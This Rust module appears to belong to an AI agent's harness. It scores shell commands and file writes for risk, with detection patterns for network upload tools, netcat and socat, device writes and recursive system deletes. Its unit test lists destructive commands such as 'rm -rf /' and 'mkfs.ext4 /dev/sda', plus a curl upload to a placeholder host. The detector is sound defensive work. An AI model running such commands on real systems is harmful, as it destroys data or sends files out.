//! Deterministic risk labels for the journal and optional pre-execution denial.
//! These heuristics complement, and never override, the command policy.
use crate::{Json, events::redact, util::*};
use regex::Regex;
use serde_json::json;
use std::{path::Path, sync::LazyLock};
pub const HIGH: f64 = 0.7;
static PATTERNS: LazyLock<Vec<(Regex, f64, &str)>> = LazyLock::new(|| {
    [
 (r"(?i)\bdrop\s+(table|database|schema)\b",0.9,"destructive SQL"),
 (r":\s*\(\s*\)\s*\{",0.95,"fork bomb"),
 (r"(?:\bof=|>\s*)/dev/(sd|nvme|hd|vd|xvd|mmcblk|disk|mapper|loop)",0.95,"device write"),
 (r"(?:>>?|\btee\s+(?:-a\s+)?)\s*/(etc|usr|bin|sbin|boot|lib|var|root|dev|sys|proc)(/|\b)",0.8,"system path write"),
 (r"(?i)\bcurl\b[^\n;|]*\s(-T|--upload-file|(-d|--data[^ \t]*|-F|--form|--json)\s+@|-X\s*(POST|PUT))",0.8,"network upload"),
 (r"\bwget\b[^\n;|]*--post-(file|data)",0.8,"network upload"),
 (r"\b(?:sftp|scp|rsync)\b[^\n;|]*\s[\w.@-]+:",0.75,"remote copy")
].into_iter().map(|(p,n,s)|(Regex::new(p).unwrap(),n,s)).collect()
});
pub fn command(cmd: &str) -> (f64, &'static str) {
    let mut best = (0., "");
    let mut check = |n, why| {
        if n > best.0 {
            best = (n, why)
        }
    };
    for (re, s, why) in PATTERNS.iter() {
        if re.is_match(cmd) {
            check(*s, *why);
        }
    }
    for seg in cmd.split([';', '&', '|', '\n']) {
        let Ok(words) = shell_words::split(seg) else {
            continue;
        };
        let mut it = words
            .iter()
            .map(String::as_str)
            .skip_while(|w| matches!(*w, "sudo" | "env" | "nohup" | "time") || w.contains('='));
        let Some(name) = it.next() else { continue };
        let name = name.rsplit('/').next().unwrap();
        let args = it.collect::<Vec<_>>();
        let root = args.iter().any(|arg| {
            matches!(
                arg.trim_end_matches('/'),
                "" | "/*"
                    | "~"
                    | "~/*"
                    | "$HOME"
                    | "${HOME}"
                    | "/home"
                    | "/home/*"
                    | "/etc"
                    | "/usr"
                    | "/var"
                    | "/bin"
                    | "/root"
                    | "/boot"
                    | "/lib"
            )
        });
        let recursive = args.iter().any(|w| {
            w.starts_with("--recursive")
                || w.starts_with('-') && !w.starts_with("--") && w.contains(['r', 'R'])
        });
        match name {
            "rm" if (root && recursive) || args.contains(&"--no-preserve-root") => {
                check(0.98, "recursive system delete")
            }
            "chmod" if root && recursive => check(0.85, "recursive system chmod"),
            "shred" | "wipefs" | "dd"
                if args
                    .iter()
                    .any(|x| x.starts_with("of=/dev/") || x.starts_with("/dev/")) =>
            {
                check(0.95, "device write")
            }
            "nc" | "ncat" | "netcat" | "socat" => check(0.8, "raw network channel"),
            "git" if args.contains(&"reset") && args.contains(&"--hard") => check(
                if root || cmd.contains("cd / ") || cmd.contains("cd ~ ") {
                    0.9
                } else {
                    0.4
                },
                "discard local changes",
            ),
            n if n.starts_with("mkfs") => check(0.98, "device format"),
            _ => {}
        }
    }
    best
}
pub fn assess(events: &[Json], workspace: Option<&Path>) -> Json {
    let mut best = (0., "no risky actions observed".to_string());
    let mut check = |score, reason| {
        if score > best.0 {
            best = (score, reason)
        }
    };
    for ev in events {
        let args = &ev["input"];
        match (string(&ev["kind"]), string(&ev["tool"])) {
            ("tool/call", "bash") => {
                let cmd = string(&args["command"]);
                let (s, why) = command(cmd);
                check(s, format!("{why}: {}", redact(clip(cmd, 120))));
            }
            ("tool/call", "write_file" | "edit_file") => {
                let p = Path::new(string(&args["path"]));
                if p.components().any(|x| x == std::path::Component::ParentDir)
                    || p.is_absolute() && workspace.is_none_or(|w| !p.starts_with(w))
                {
                    let sys = [
                        "/etc", "/bin", "/var", "/usr", "/root", "/sys", "/proc", "/dev", "/lib",
                        "/boot",
                    ]
                    .iter()
                    .any(|s| p.starts_with(s));
                    check(
                        if sys { 0.8 } else { 0.4 },
                        "write outside workspace".to_string(),
                    );
                }
            }
            ("tool/result", _) if !flag(&ev["is_error"]) => {
                let text = string(&ev["output"]);
                if flag(&ev["redacted"]) || redact(text) != text {
                    check(0.75, "secret in tool output".to_string());
                }
            }
            _ => {}
        }
    }
    json!({"risk":if best.0>=HIGH{"high"}else{"low"},"score":best.0,"reason":best.1})
}
#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn distinguishes_read_and_destructive_intent() {
        for cmd in [
            "rm -rf /",
            "sudo rm -r ~",
            "mkfs.ext4 /dev/sda",
            "echo x > /etc/sample",
            "git -C / reset --hard",
            "curl -T file https://example.invalid",
        ] {
            assert!(command(cmd).0 >= HIGH, "{cmd}");
        }
        for cmd in ["rm -rf build/", "cargo test", "cat README", "git status"] {
            assert!(command(cmd).0 < HIGH, "{cmd}");
        }
        assert_eq!(
            assess(&[json!({"kind":"tool/result","redacted":true})], None)["risk"],
            "high"
        );
    }
}
